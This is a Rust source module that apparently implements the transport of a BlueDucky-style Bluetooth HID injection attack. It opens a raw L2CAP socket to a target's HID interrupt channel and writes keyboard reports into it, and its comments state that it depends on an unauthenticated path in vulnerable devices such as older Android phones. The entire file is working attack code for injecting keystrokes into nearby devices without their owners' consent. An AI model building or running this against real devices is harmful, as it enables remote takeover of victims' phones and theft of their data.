//! Raw L2CAP HID injection (Linux only).
//!
//! Ports the classic BlueDucky transport: open an L2CAP socket
//! (AF_BLUETOOTH/BTPROTO_L2CAP), connect to the target's HID interrupt
//! channel (PSM 0x11), and write 8-byte HID boot-keyboard reports with a
//! small inter-report delay. The target's HID host role accepts these on
//! the unauthenticated path BlueDucky targets (e.g. BlueBorne-era
//! Android), which is the entire point -- pairing would defeat it.
//!
//! Hardware path: NOT validated from the dev box (no Linux BT stack
//! there). Per project rule, never claim hardware-verified without
//! on-device confirmation -- the sockaddr layout is unit-tested in
//! `addr.rs` and the byte-level protocol matches the reference Python
//! implementation.

use crate::addr::{sockaddr_l2, PSM_HID_INTERRUPT};
use anyhow::{Context, Result};

/// Connect to `mac`'s HID interrupt channel and write every report,
/// `inter_report_delay_ms` apart. Returns Ok once the full payload is on
/// the wire (no visual confirmation possible over the wire).
pub async fn inject_l2cap(
    mac: &str,
    reports: &[Vec<u8>],
    inter_report_delay_ms: u64,
) -> Result<()> {
    let sockaddr = sockaddr_l2(mac)?;

    // Blocking socket ops inside spawn_blocking -- connect/write to a
    // nearby BT device are sub-second, but a dead target shouldn't stall
    // the agent's async runtime.
    let mac_owned = mac.to_string();
    let reports_owned: Vec<Vec<u8>> = reports.to_vec();
    tokio::task::spawn_blocking(move || unsafe {
        let fd = libc::socket(
            libc::AF_BLUETOOTH,
            libc::SOCK_SEQPACKET,
            libc::BTPROTO_L2CAP,
        );
        if fd < 0 {
            anyhow::bail!("l2cap socket: {}", std::io::Error::last_os_error());
        }
        let result = (|| -> Result<()> {
            let ret = libc::connect(
                fd,
                sockaddr.as_ptr() as *const libc::sockaddr,
                sockaddr.len() as libc::socklen_t,
            );
            if ret < 0 {
                anyhow::bail!(
                    "l2cap connect to {mac_owned}: {}",
                    std::io::Error::last_os_error()
                );
            }
            for report in &reports_owned {
                let n = libc::write(fd, report.as_ptr() as *const libc::c_void, report.len());
                if n < 0 {
                    anyhow::bail!(
                        "l2cap write to {mac_owned}: {}",
                        std::io::Error::last_os_error()
                    );
                }
                if inter_report_delay_ms > 0 {
                    std::thread::sleep(std::time::Duration::from_millis(inter_report_delay_ms));
                }
            }
            Ok(())
        })();
        libc::close(fd);
        result
    })
    .await
    .context("l2cap task join")??;

    let _ = PSM_HID_INTERRUPT; // keep the shared const referenced
    Ok(())
}
